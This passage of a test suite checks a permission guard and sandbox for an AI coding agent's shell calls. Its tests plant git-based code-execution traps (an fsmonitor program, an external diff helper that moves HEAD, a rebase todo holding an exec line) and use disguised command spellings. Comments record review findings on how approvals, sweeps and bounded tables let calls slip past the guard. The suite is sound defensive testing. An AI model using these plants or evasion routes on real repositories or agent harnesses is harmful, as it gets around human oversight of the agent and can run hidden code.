    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "init");
    g("remote", "add", "origin", `ssh://automode-test.invalid${origin}`);
    g("push", "-q", "origin", "HEAD:refs/heads/main");
    g("checkout", "-q", "-b", "feature/r3");
    g("push", "-q", "-u", "origin", "feature/r3");
  });
  after(() => {
    process.env.PATH = pathBefore;
    g("remote", "remove", "origin");
    fs.rmSync(bin, { recursive: true, force: true });
  });
  const PUSH = "git push";
  const WRITER = "git checkout main";
  let n = 0;
  // The hooks of one call, one at a time, so that a test can interleave two calls.
  const decided = (host: Host, command: string, o: { sessionID?: string; background?: boolean } = {}) => {
    const id = `r3-${++n}`;
    const sessionID = o.sessionID ?? "r3";
    const decision = host.tool({ tool: "shell", sessionID, messageID: "m3", id, input: { command, ...(o.background ? { background: true } : {}) } });
    const run = async () => {
      const shell = { command, cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> };
      await host.shell(shell);
      const permission: any = { sessionID, action: "shell", resources: [command], source: { type: "tool", messageID: "m3", id }, effect: "allow" };
      await host.permission(permission);
      return { shell, permission };
    };
    const over = () => host.after({ tool: "shell", sessionID, messageID: "m3", id, status: "completed" });
    return { id, decision, run, over };
  };
  const whole = async (host: Host, command: string, o: { sessionID?: string; background?: boolean } = {}) => {
    const c = decided(host, command, o);
    await c.decision;
    return { ...c, ...(await c.run()) };
  };
  const push = () => start({ allowFeatureBranchPush: true });

  test("r4 21: a call decided before a pause asks when its permission is applied, and says how to resume", async () => {
    const host = await start({ useClassifier: false });
    const pending = decided(host, "git status --short", { sessionID: "pending" });
    await pending.decision;
    const writer = await whole(host, "git status", { sessionID: "writer" });
    const file = path.join(project, ".git/config.worktree");
    fs.writeFileSync(file, "[core]\n");
    try {
      await writer.over();
      const result = await pending.run();
      assert.equal(result.permission.effect, "ask");
      assert.match(result.permission.message, /To resume.*touch/);
    } finally {
      fs.rmSync(file, { force: true });
      for (const n of fs.readdirSync(path.dirname(file))) if (n.startsWith("automode-quarantine-config.worktree-")) fs.rmSync(path.join(path.dirname(file), n));
    }
  });
  test("r4 21: a call whose process outlives its hook is checked again when the process is gone", async () => {
    const host = await start({ useClassifier: false });
    const c = await whole(host, "git status");
    assert.equal(c.permission.effect, "allow");
    const child = spawn("/bin/sleep", ["30"], { env: c.shell.env as NodeJS.ProcessEnv, stdio: "ignore" });
    await new Promise<void>((resolve) => child.once("spawn", resolve));
    const gone = new Promise((resolve) => child.once("exit", resolve));
    const file = path.join(project, ".git/config.worktree");
    try {
      await c.over();
      fs.writeFileSync(file, "[core]\n");
      child.kill();
      await gone;
      const next = await whole(host, "ls");
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /moved to/);
      assert.ok(!fs.existsSync(file));
    } finally {
      if (child.exitCode === null && child.signalCode === null) {
        child.kill();
        await gone;
      }
      fs.rmSync(file, { force: true });
      for (const n of fs.readdirSync(path.dirname(file))) if (n.startsWith("automode-quarantine-config.worktree-")) fs.rmSync(path.join(path.dirname(file), n));
    }
  });

  test("r4 21: completion preserves a linked worktree commondir and ignores a removed plant", async () => {
    const wt = path.join(tmp, "r4-linked");
    g("worktree", "add", "-q", "--detach", wt);
    try {
      const pointer = fs.readFileSync(path.join(wt, ".git"), "utf8").trim().slice(8);
      const file = path.join(pointer, "commondir");
      const original = fs.readFileSync(file, "utf8");
      const host = await start({ useClassifier: false });
      const c = await call(host, "git status", { sessionID: "r4-21-neighbour" });
      assert.equal(c.permission.effect, "allow", c.permission.message);
      const transient = path.join(project, ".git", "config.worktree");
      fs.writeFileSync(transient, "[core]\nfsmonitor = ./plant\n");
      fs.rmSync(transient);
      await host.after({ tool: "shell", sessionID: "r4-21-neighbour", messageID: "m1", id: c.id, status: "completed" });
      assert.equal(fs.readFileSync(file, "utf8"), original);
      const next = await call(host, "git status", { sessionID: "r4-21-neighbour" });
      assert.equal(next.permission.effect, "allow", next.permission.message);
    } finally { g("worktree", "remove", "--force", wt); }
  });

  test("r4 21: a call whose shell never started renames nothing", async () => {
    const host = await start({ useClassifier: false });
    const c = decided(host, "git status", { sessionID: "c-second-never-ran" });
    await c.decision;
    const p = path.join(project, ".git/config.worktree");
    fs.writeFileSync(p, "[core]\n");
    try {
      await c.over();
      assert.ok(fs.existsSync(p));
    } finally {
      fs.rmSync(p, { force: true });
      for (const n of fs.readdirSync(path.dirname(p))) if (n.startsWith("automode-quarantine-config.worktree-")) fs.rmSync(path.join(path.dirname(p), n));
    }
  });
  test("r4 21: a renamed plant pauses every session", async () => {
    const host = await start({ useClassifier: false });
    await call(host, "git status", { sessionID: "c-second-other" });
    const c = await call(host, "git status", { sessionID: "c-second-writer" });
    const p = path.join(project, ".git/config.worktree");
    fs.writeFileSync(p, "[core]\n");
    try {
      await host.after({ tool: "shell", sessionID: "c-second-writer", messageID: "m1", id: c.id, status: "completed" });
      const next = await call(host, "ls", { sessionID: "c-second-other" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /moved to/);
    } finally {
      fs.rmSync(p, { force: true });
      for (const n of fs.readdirSync(path.dirname(p))) if (n.startsWith("automode-quarantine-config.worktree-")) fs.rmSync(path.join(path.dirname(p), n));
    }
  });
  for (const where of ["main", "nested", "module"]) for (const name of ["commondir", "config.worktree"]) for (const link of [false, true]) {
    test(`r4 21: completion quarantines ${where} ${name}${link ? " symlink" : ""}`, async () => {
      const base = where === "main" ? path.join(project, ".git") : where === "nested" ? path.join(project, "r4-nested", ".git") : path.join(project, ".git", "modules", "r4-module");
      if (where !== "main") execFileSync("git", where === "nested" ? ["init", "-q", path.dirname(base)] : ["init", "-q", "--bare", base]);
      const planted = path.join(base, name);
      const host = await start({ useClassifier: false });
      const c = await call(host, where === "nested" ? "git -C r4-nested status" : "git status", { sessionID: "r4-21" });
      assert.equal(c.permission.effect, "allow", c.permission.message);
      if (link) fs.symlinkSync(origin, planted);
      else fs.writeFileSync(planted, name === "commondir" ? origin + "\n" : "[core]\nfsmonitor = ./planted-program\n");
      try {
        await host.after({ tool: "shell", sessionID: "r4-21", messageID: "m1", id: c.id, status: "completed" });
        assert.equal(fs.existsSync(planted), false, "git must no longer see the planted file before after returns");
        const saved = fs.readdirSync(base).find((n) => n.startsWith(`automode-quarantine-${name}-`));
        assert.ok(saved, "the planted file is preserved under a name git never reads");
        assert.equal(fs.lstatSync(path.join(base, saved)).isSymbolicLink(), link);
        const next = await call(host, "ls", { sessionID: "r4-21" });
        assert.equal(next.permission.effect, "ask");
        assert.ok(next.permission.message.includes(planted));
        assert.ok(next.permission.message.includes(saved));
      } finally {
        fs.rmSync(planted, { force: true });
        for (const n of fs.readdirSync(base)) if (n.startsWith(`automode-quarantine-${name}-`)) fs.rmSync(path.join(base, n));
        if (where !== "main") fs.rmSync(where === "nested" ? path.join(project, "r4-nested") : base, { recursive: true, force: true });
      }
    });
  }

  test("r4 23: external diff can move HEAD beside a checked push", async () => {
    const file = path.join(project, "r4-diff.txt");
    const helper = path.join(project, "r4-external-diff");
    const head = path.join(project, ".git", "HEAD");
    const originalHead = fs.readFileSync(head);
    const global = process.env.GIT_CONFIG_GLOBAL!;
    const originalGlobal = fs.readFileSync(global);
    fs.writeFileSync(file, "before\n");
    g("add", "r4-diff.txt");
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "diff fixture");
    fs.writeFileSync(file, "after\n");
    fs.writeFileSync(helper, "#!/bin/sh\nprintf 'ref: refs/heads/main\\n' > .git/HEAD\n", { mode: 0o755 });
    fs.appendFileSync(global, `\n[diff]\n\texternal = ${helper}\n`);
    try {
      const host = await push();
      const p = await whole(host, PUSH);
      assert.equal(p.permission.effect, "allow", p.permission.message);
      const d = await whole(host, "git diff --ext-diff");
      if (d.permission.effect === "allow") {
        const r = spawnSync(d.shell.shell, ["-c", d.shell.command], { cwd: project, env: d.shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
        assert.equal(r.status, 0, r.stderr);
        assert.equal(fs.readFileSync(head, "utf8"), "ref: refs/heads/main\n", "the external diff really moved HEAD");
      }
      assert.equal(d.permission.effect, "ask", "a writable .git must not run beside the push");
      // (Council project review 10, round 36: not approved, it ends without running: an approved
      // ask would count as a write anywhere in the project, and the diff after it would ask.)
      await host.after({ tool: "shell", sessionID: "r3", messageID: "m3", id: d.id, status: "error" });
      await p.over();
      assert.equal((await whole(host, "git diff --ext-diff")).permission.effect, "allow");
    } finally {
      fs.writeFileSync(head, originalHead);
      fs.writeFileSync(global, originalGlobal);
      fs.writeFileSync(file, "before\n");
      fs.rmSync(helper, { force: true });
    }
  });

  test("r3 18: the push and the git-only call are each allowed on their own", async () => {
    const host = await push();
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "allow", p.permission.message);
    await p.over();
    const w = await whole(host, WRITER);
    assert.equal(w.permission.effect, "allow", w.permission.message);
    await w.over();
  });
  test("r3 18: a push asks while a git-only call decided before it may still run", async () => {
    const host = await push();
    const w = await whole(host, WRITER);
    assert.equal(w.permission.effect, "allow");
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "ask", "the checkout could land between the dry run and the push");
    await p.over();
    await w.over();
    const after = await whole(host, PUSH);
    assert.equal(after.permission.effect, "allow", after.permission.message);
  });
  test("r3 18: a git-only call asks while an allowed push may still run", async () => {
    const host = await push();
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "allow");
    const w = await whole(host, WRITER);
    assert.equal(w.permission.effect, "ask", w.permission.message);
    const other = await whole(host, WRITER, { sessionID: "r3-subagent" });
    assert.equal(other.permission.effect, "ask", "another session in the same checkout");
    await p.over();
    assert.equal((await whole(host, WRITER)).permission.effect, "allow");
  });
  // Round 4 (cross-check of finding 16): the marks are read from the text that runs. A push or a
  // git-only call spelled so that only the printed text shows it holds the same marks.
  for (const spelled of ["git push # the feature branch", "git pu\\\nsh", "git {push,}", "g''it push"]) {
    test(`r4 16: a push spelled ${JSON.stringify(spelled)} holds the push mark`, async () => {
      const host = await push();
      const p = await whole(host, spelled);
      assert.equal(p.permission.effect, "allow", p.permission.message);
      const w = await whole(host, WRITER);
      assert.equal(w.permission.effect, "ask", w.permission.message);
      await p.over();
      const again = await whole(host, WRITER);
      assert.equal(again.permission.effect, "allow", again.permission.message);
      const late = await whole(host, spelled);
      assert.equal(late.permission.effect, "ask", "the checkout may still run");
      await again.over();
      await late.over();
    });
  }
  test("r4 16: with the sandbox off, a git call spelled with quotes still counts as one that can move HEAD", async () => {
    const host = await start({ allowFeatureBranchPush: true, sandbox: false });
    const w = await whole(host, "g''it checkout main");
    assert.equal(w.permission.effect, "allow", w.permission.message);
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "ask", p.permission.message);
    await p.over();
    await w.over();
  });
  test("r3 18: a git-only call decided while the push is being checked asks", async () => {
    const host = await push();
    const p = decided(host, PUSH);
    const w = decided(host, WRITER);
    await Promise.all([p.decision, w.decision]);
    const [pr, wr] = [await p.run(), await w.run()];
    assert.notEqual(pr.permission.effect === "allow" && wr.permission.effect === "allow", true, "both ran without a prompt");
    assert.equal(wr.permission.effect, "ask");
  });
  test("r3 18: a prompt shown while a checked push may still run says so", async () => {
    const host = await push();
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "allow");
    // Asked (git writing .git from a call that is not git-only), and run unsandboxed if approved.
    const a = await whole(host, "git checkout main && npm test");
    assert.equal(a.permission.effect, "ask");
    assert.match(a.permission.message, /push .*still running/);
    await p.over();
  });
  test("review 10: a prompt approved after it waited past the hour holds a push back while it runs", async () => {
    // (Round 37, Opus: the sweep retired the unanswered ask after NEVER_STARTED_MS; approved
    // later, it ran unseen, and a push in another session was allowed beside it.)
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await push();
    const a = await whole(host, "git checkout main && npm test");
    assert.equal(a.permission.effect, "ask");
    mock.timers.tick(61 * 60_000);
    assert.equal((await whole(host, "ls", { sessionID: "r37-other" })).permission.effect, "allow");
    await host.emit({ type: "permission.asked", data: { id: `per_${a.id}`, sessionID: "r3", action: "shell", resources: ["git checkout main && npm test"], source: { type: "tool", messageID: "m3", id: a.id } } });
    await host.emit({ type: "permission.replied", data: { sessionID: "r3", requestID: `per_${a.id}`, reply: "once" } });
    const p = await whole(host, PUSH, { sessionID: "r37-subagent" });
    assert.equal(p.permission.effect, "ask", p.permission.message);
    assert.match(p.permission.message ?? "", /you were asked about/);
  });
  const replyOnce = async (host: Host, id: string, command: string) => {
    await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: "r3", action: "shell", resources: [command], source: { type: "tool", messageID: "m3", id } } });
    await host.emit({ type: "permission.replied", data: { sessionID: "r3", requestID: `per_${id}`, reply: "once" } });
  };
  test("review 10: an approved call holds a push back until its tool call ends, its marker or not", async () => {
    // (Round 38, Sol: approved, it runs unsandboxed and may empty its environment, `exec -c`;
    // past the grace no process of it carries the marker, but its tool call has not ended.)
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await push();
    const command = "exec -c bash -c 'git checkout main && npm test'";
    const a = await whole(host, command);
    assert.equal(a.permission.effect, "ask");
    await replyOnce(host, a.id, command);
    mock.timers.tick(5 * 60_000);
    const p = await whole(host, PUSH, { sessionID: "r38-subagent" });
    assert.equal(p.permission.effect, "ask", p.permission.message);
    await host.after({ tool: "shell", sessionID: "r3", messageID: "m3", id: a.id, status: "completed" });
    await host.after({ tool: "shell", sessionID: "r38-subagent", messageID: "m3", id: p.id, status: "error" });
    assert.equal((await whole(host, PUSH, { sessionID: "r38-subagent" })).permission.effect, "allow");
  });
  test("review 10: a prompt left unanswered keeps its call past the table's bound", async () => {
    // (Round 38, Sol: retired by the sweep after the hour, the call was then dropped from the
    // table once 500 calls followed, and its approval found nothing.)
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    // (The sandbox off: no plan for each of the 505 calls that fill the table.)
    const host = await start({ allowFeatureBranchPush: true, sandbox: false });
    const command = "git checkout main && npm test";
    const a = await whole(host, command);
    assert.equal(a.permission.effect, "ask");
    mock.timers.tick(61 * 60_000);
    for (let i = 0; i < 505; i++) await host.tool({ tool: "shell", sessionID: "r38-many", messageID: "m9", id: `many-${i}`, input: { command: "true" } });
    await replyOnce(host, a.id, command);
    const p = await whole(host, PUSH, { sessionID: "r38-subagent" });
    assert.equal(p.permission.effect, "ask", p.permission.message);
  });
  test("review 10: a shell left as it is begins with a command, so opencode always asks for it", async () => {
    // (Round 43, Sol: opencode asks nothing for a call in which it finds no command, `cd src >
    // .git/config`, and such a shell, left as it is for its prompt, ran without one.)
    const host = await start({ useClassifier: false });
    // (And Opus: a call of declarations alone, `export -p`, which prints the whole environment.)
    for (const command of ["cd . > .git/r43-config", "> .git/r43-config", "R43=1 > .git/r43-config", "git checkout main && npm test", "export -p", "declare -p", "typeset -p", "readonly -p", "export"]) {
      const { shell, permission } = await call(host, command, { sessionID: "r43" });
      assert.notEqual(permission.effect, "allow", command);
      assert.equal(shell.command, asWritten(command), command);
      assert.equal(shell.shell, "/bin/bash", command);
    }
    assert.ok(!fs.existsSync(path.join(project, ".git/r43-config")));
    // Allowed: run as judged, in the sandbox, and as written.
    const allowed = await call(host, "ls", { sessionID: "r43" });
    assert.equal(allowed.permission.effect, "allow");
    assert.equal(allowed.shell.command, "ls");
    assert.ok(wrapped(allowed.shell));
    // The sandbox off: the printed text, with no line before it.
    const off = await start({ useClassifier: false, sandbox: false });
    const plain = await call(off, "ls", { sessionID: "r43-off" });
    assert.equal(plain.permission.effect, "allow");
    assert.equal(plain.shell.command, "ls");
  });
  test("review 10: a command whose shell has not come yet keeps its place while 200 others are decided", async () => {
    // (Round 40, Opus: the commands waiting for their shell were bounded at 200, oldest first,
    // and a shell that came after found none: no marker, and its call asked.)
    const host = await start({ sandbox: false });
    const first = decided(host, "ls");
    await first.decision;
    for (let i = 0; i < 205; i++) await host.tool({ tool: "shell", sessionID: "r40-many", messageID: "m9", id: `wait-${i}`, input: { command: `ls r40-${i}` } });
    const { shell, permission } = await first.run();
    assert.equal(permission.effect, "allow", permission.message);
    assert.match(String(shell.env.AUTOMODE_CALL ?? ""), /\./);
  });
  test("review 10: a prompt left unanswered keeps its request past the bound on prompts", async () => {
    // (Round 39, Opus: 200 later prompts pushed its request out of the map, and its reply then
    // found no call.)
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await push();
    const command = "git checkout main && npm test";
    const a = await whole(host, command);
    assert.equal(a.permission.effect, "ask");
    await host.emit({ type: "permission.asked", data: { id: `per_${a.id}`, sessionID: "r3", action: "shell", resources: [command], source: { type: "tool", messageID: "m3", id: a.id } } });
    mock.timers.tick(61 * 60_000);
    for (let i = 0; i < 205; i++) await host.emit({ type: "permission.asked", data: { id: `per_many_${i}`, sessionID: "r39-many", action: "shell", resources: ["true"], source: { type: "tool", messageID: "m9", id: `many-${i}` } } });
    // Unanswered past the hour, it holds nothing back.
    const before = await whole(host, PUSH, { sessionID: "r39-subagent" });
    assert.equal(before.permission.effect, "allow", before.permission.message);
    await host.after({ tool: "shell", sessionID: "r39-subagent", messageID: "m3", id: before.id, status: "completed" });
    await host.emit({ type: "permission.replied", data: { sessionID: "r3", requestID: `per_${a.id}`, reply: "once" } });
    const p = await whole(host, PUSH, { sessionID: "r39-subagent" });
    assert.equal(p.permission.effect, "ask", p.permission.message);
  });
  test("review 10: a background prompt approved by its completion holds a push back while its process runs", async () => {
    // (Round 38, Sol: retired after the hour, its approval learned from the completion, which a
    // background call reports while its process lives on.)
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await push();
    const command = "git checkout main && npm test";
    const a = await whole(host, command, { background: true });
    assert.equal(a.permission.effect, "ask");
    mock.timers.tick(61 * 60_000);
    assert.equal((await whole(host, "ls", { sessionID: "r38-other" })).permission.effect, "allow");
    const child = spawn("sleep", ["30"], { env: a.shell.env as NodeJS.ProcessEnv, stdio: "ignore" });
    const gone = new Promise((r) => child.on("exit", r));
    try {
      await host.after({ tool: "shell", sessionID: "r3", messageID: "m3", id: a.id, status: "completed" });
      const p = await whole(host, PUSH, { sessionID: "r38-subagent" });
      assert.equal(p.permission.effect, "ask", p.permission.message);
      await host.after({ tool: "shell", sessionID: "r38-subagent", messageID: "m3", id: p.id, status: "error" });
    } finally {
      child.kill();
      await gone;
    }
    assert.equal((await whole(host, PUSH, { sessionID: "r38-subagent" })).permission.effect, "allow");
  });
  test("r3 18: a push run in the background asks", async () => {
    const host = await push();
    const p = await whole(host, PUSH, { background: true });
    assert.equal(p.permission.effect, "ask");
  });
  test("r3 18: a push moved to the background holds the mark until its process is gone", async () => {
    const host = await push();
    const p = await whole(host, PUSH);
    assert.equal(p.permission.effect, "allow");
    // Its shell is still running (a stand-in with the same environment) when the tool call ends.
    const child = spawn("sleep", ["30"], { env: p.shell.env as NodeJS.ProcessEnv, stdio: "ignore" });
    const gone = new Promise((r) => child.on("exit", r));
    try {
      await p.over();
      assert.equal((await whole(host, WRITER)).permission.effect, "ask");
    } finally {
      child.kill();
      await gone;
    }
    assert.equal((await whole(host, WRITER)).permission.effect, "allow");
  });

  test("r3 33: state a git-only call leaves that its subcommands do not explain pauses the session when the call is over", async () => {
    const host = await start();
    const merge = path.join(project, ".git", "rebase-merge");
    try {
      const status = await whole(host, "git status");
      assert.equal(status.permission.effect, "allow", status.permission.message);
      // What a hook run by the call could leave: a stopped rebase with a command in its todo.
      fs.mkdirSync(merge);
      fs.writeFileSync(path.join(merge, "git-rebase-todo"), "exec touch planted\n");
      await status.over();
      const next = await whole(host, "ls");
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /paused.*rebase-merge/);
    } finally {
      fs.rmSync(merge, { recursive: true, force: true });
    }
  });
  test("r3 33: state appearing after the git-only call is over is the user's own", async () => {
    const host = await start();
    const head = path.join(project, ".git", "MERGE_HEAD");
    try {
      const status = await whole(host, "git status");
      assert.equal(status.permission.effect, "allow", status.permission.message);
      await status.over();
      fs.writeFileSync(head, "0".repeat(40) + "\n");
      const next = await whole(host, "ls");
      assert.equal(next.permission.effect, "allow", next.permission.message);
    } finally {
      fs.rmSync(head, { force: true });
    }
  });

  // Round 4, finding 4, as the hooks carry it: what an approved command writes is recorded when
  // it has run, and a git call's changes to the work tree are settled once the call is over.
  test("r4 4: what an approved command wrote is the session's writing", async () => {
    const host = await start({ useClassifier: false });
    const script = path.join(project, "r4-approved.sh");
    // A script that was there before the session, in a directory of its own.
    const old = path.join(project, "r4-old");
    fs.mkdirSync(old);
    fs.writeFileSync(path.join(old, "old.sh"), "#!/bin/sh\necho old\n", { mode: 0o755 });
    g("add", "r4-old");
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "an old script");
    try {
      const before = await whole(host, "cd r4-old && ./old.sh");
      assert.equal(before.permission.effect, "allow", before.permission.message);
      await before.over();
      const asked = await whole(host, "git config user.name r4 && printf '#!/bin/sh\\necho hi\\n' > r4-approved.sh && chmod +x r4-approved.sh");
      assert.equal(asked.permission.effect, "ask", asked.permission.message);
      // The user approves, and the command does what it says.
      fs.writeFileSync(script, "#!/bin/sh\necho hi\n", { mode: 0o755 });
      await asked.over();
      // The file itself is caught by its change time (the first line) ...
      const run = await whole(host, "./r4-approved.sh");
      assert.equal(run.permission.effect, "ask");
      assert.match(run.permission.message, /runs r4-approved\.sh, changed since this session began/);
      // ... and the approval recorded the write (the second line): an old script that runs where
      // it lies goes to the model for it (B7-2), which nothing but the record makes it do.
      const beside = await whole(host, "cd r4-old && ./old.sh");
      assert.equal(beside.permission.effect, "ask");
      // (Council project review 2, round 16: an approved ask marks every writable root as well, and
      // that mark may be the reason given.)
      assert.match(beside.permission.message, /runs old\.sh after this session wrote \S*r4-approved\.sh|runs \.\/old\.sh, in a place where this session wrote files the guard cannot list/);
    } finally {
      fs.rmSync(script, { force: true });
      g("rm", "-q", "-r", "-f", "r4-old");
      g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "the old script gone");
    }
  });
  test("r4 4: once a git call is over, the files it changed are marked and the rest of the repository is not", async () => {
    const host = await start({ useClassifier: false });
    const here = g("rev-parse", "--abbrev-ref", "HEAD").toString().trim();
    // Two directories: the checkout changes a script in one of them. (B7-2: a script goes to the
    // model when the session wrote where it lives or runs, or above; so each is run where it lies.)
    for (const name of ["r4-a/same.sh", "r4-b/changed.sh", "r4-b/beside.sh"]) {
      fs.mkdirSync(path.dirname(path.join(project, name)), { recursive: true });
      fs.writeFileSync(path.join(project, name), "#!/bin/sh\necho one\n", { mode: 0o755 });
    }
    g("add", "r4-a", "r4-b");
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "three scripts");
    g("checkout", "-q", "-b", "r4-d1");
    fs.writeFileSync(path.join(project, "r4-b", "changed.sh"), "#!/bin/sh\necho two\n", { mode: 0o755 });
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qam", "one of them changes");
    g("checkout", "-q", here);
    try {
      const checkout = await whole(host, "git checkout r4-d1");
      assert.equal(checkout.permission.effect, "allow", checkout.permission.message);
      // While the call may still run, the whole repository counts as written. (The prompt is not
      // answered: an approved call that was the model's to judge marks the project, B7-2.)
      const during = await whole(host, "cd r4-a && ./same.sh");
      assert.equal(during.permission.effect, "ask", "a script run beside a git call that is still writing");
      assert.match(during.permission.message, /in a place where this session wrote files the guard cannot list/);
      g("checkout", "-q", "r4-d1");
      await checkout.over();
      // (B8-3: what git changed is a write of the session in the project, so the script in the
      // other directory goes to the model too. The record is now the file git changed, by name,
      // and no longer the whole repository.)
      const same = await whole(host, "cd r4-a && ./same.sh");
      assert.equal(same.permission.effect, "ask", same.permission.message);
      assert.match(same.permission.message, /runs same\.sh after this session wrote \.\.\/r4-b\/changed\.sh/);
      // The changed file is caught by its change time (the first line) ...
      const changed = await whole(host, "cd r4-b && ./changed.sh");
      assert.equal(changed.permission.effect, "ask");
      assert.match(changed.permission.message, /runs changed\.sh, changed since this session began/);
      // ... and git's change is recorded for it (D1, the second line): the script beside it, which
      // nothing changed, goes to the model because of that record.
      const beside = await whole(host, "cd r4-b && ./beside.sh");
      assert.equal(beside.permission.effect, "ask");
      assert.match(beside.permission.message, /runs beside\.sh after this session wrote changed\.sh/);
    } finally {
      g("checkout", "-q", "-f", here);
      g("branch", "-q", "-D", "r4-d1");
      g("rm", "-q", "-r", "-f", "r4-a", "r4-b");
      g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "scripts gone");
    }
  });

  const reply = async (host: Host, id: string) => {
    await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: "x", action: "shell", resources: [], source: { type: "tool", messageID: "m3", id } } });
    await host.emit({ type: "permission.replied", data: { requestID: `per_${id}`, reply: "once" } });
  };
  const edit = async (host: Host, target: string) => {
    const event: any = { sessionID: "r3", action: "edit", resources: [target], effect: "allow" };
    await host.permission(event);
    return event.effect;
  };
  test("r3 36: while an approved command may create a repository, calls that could write there ask", async () => {
    const host = await start();
    const first = await whole(host, "ls");
    assert.equal(first.permission.effect, "allow");
    await first.over();
    const dir = path.join(project, "r3-window");
    const init = await whole(host, "git init r3-window");
    assert.equal(init.permission.effect, "ask");
    await reply(host, init.id);
    try {
      assert.equal((await whole(host, "ls")).permission.effect, "ask", "a sandboxed call could plant a repository there now");
      assert.equal((await whole(host, "ls", { sessionID: "r3-subagent" })).permission.effect, "ask");
      assert.equal(await edit(host, path.join(dir, "HEAD")), "ask");
      execFileSync("git", ["init", "-q", dir]);
      await init.over();
      const next = await whole(host, "ls");
      assert.equal(next.permission.effect, "allow", next.permission.message);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  test("r3 36: an approval while a sandboxed call is still running expects nothing", async () => {
    const host = await start();
    const running = await whole(host, "ls -R");
    assert.equal(running.permission.effect, "allow");
    const dir = path.join(project, "r3-window2");
    const init = await whole(host, "git init r3-window2");
    await reply(host, init.id);
    try {
      // The repository may be the running call's, planted in the place the approval named.
      execFileSync("git", ["init", "-q", dir]);
      await init.over();
      await running.over();
      const next = await whole(host, "ls");
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /paused.*r3-window2/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  // B10-9: the other edit that asks (an approved command may be creating a repository there):
  // approved, what it writes is the session's as well.
  test("r4 B10-9: an edit asked about while an approved command may create a repository, once approved, is a session write", async () => {
    fs.writeFileSync(path.join(project, "b10-window-run.sh"), "#!/bin/sh\n. ./r3-window3/b10.sh\n", { mode: 0o755 });
    g("add", "b10-window-run.sh");
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "b10 window script");
    const host = await start({ useClassifier: false });
    const dir = path.join(project, "r3-window3");
    try {
      const before = await whole(host, "./b10-window-run.sh", { sessionID: "b10w" });
      assert.equal(before.permission.effect, "allow", before.permission.message);
      await before.over();
      const init = await whole(host, "git init r3-window3", { sessionID: "b10w" });
      assert.equal(init.permission.effect, "ask");
      await reply(host, init.id);
      const target = path.join(dir, "b10.sh");
      const id = `b10w-${++n}`;
      const source = { type: "tool", messageID: "m10", id };
      const edited: any = { sessionID: "b10w", action: "edit", resources: [target], source, effect: "allow" };
      await host.permission(edited);
      assert.equal(edited.effect, "ask");
      assert.match(edited.message, /approved command may still be creating a repository/);
      await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: "b10w", action: "edit", resources: [target], source } });
      await host.emit({ type: "permission.replied", data: { sessionID: "b10w", requestID: `per_${id}`, reply: "once" } });
      execFileSync("git", ["init", "-q", dir]);
      await init.over();
      const after = await whole(host, "./b10-window-run.sh", { sessionID: "b10w" });
      assert.equal(after.permission.effect, "ask", after.permission.message);
      assert.match(after.permission.message, /leave this to the model/);
      // (Round 16: or the mark every approved ask now leaves.)
      assert.match(after.permission.message, /b10\.sh|in a place where this session wrote files the guard cannot list/);
      // Council project review 1: another session of the project shares the record.
      const other = await whole(host, "./b10-window-run.sh", { sessionID: "b10w-other" });
      assert.equal(other.permission.effect, "ask", other.permission.message);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      g("rm", "-q", "b10-window-run.sh");
      g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "b10 window script gone");
    }
  });
});

// Round 3, finding 37: only shells whose syntax the checks model are wrapped. bash is, and `sh`
// when it really is bash (after every symbolic link, /etc/alternatives included). dash (round 4,
// finding 15), zsh and any other shell (busybox, mksh, ksh, yash) is not: every allow asks through
// "its shell could not be sandboxed". A shell named bash that really is another program asks too.
describe("r3 37: which shells are wrapped", () => {
  const shells = path.join(tmp, "r3-37-shells");
  const which = (name: string) => ["/usr/bin", "/bin"].map((d) => path.join(d, name)).find((p) => fs.existsSync(p));
  // `<dir>/<name>` as a symbolic link to `target`.
  const link = (dir: string, name: string, target: string) => {
    fs.mkdirSync(path.join(shells, dir), { recursive: true });
    const p = path.join(shells, dir, name);
    fs.rmSync(p, { force: true });
    fs.symlinkSync(target, p);
    return p;
  };
  // A stand-in program called `name`: not a shell the checks model.
  const other = (name: string) => {
    fs.mkdirSync(path.join(shells, "progs"), { recursive: true });
    const p = path.join(shells, "progs", name);
    fs.copyFileSync(which("bash")!, p);
    fs.chmodSync(p, 0o755);
    return p;
  };
  const wrappedAs = (shell: { shell: string }, name: string) => shell.shell === path.join(ROOT, "sandbox", "bin", name);
  test("r3 37: zsh asks: its shell is left alone", async () => {
    const { permission, shell } = await call(await start(), "ls", { shell: "/usr/bin/zsh" });
    assert.equal(shell.shell, "/usr/bin/zsh");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /could not be sandboxed/);
  });
  // Round 4, finding 15 (decided after three rounds each found text dash reads another way
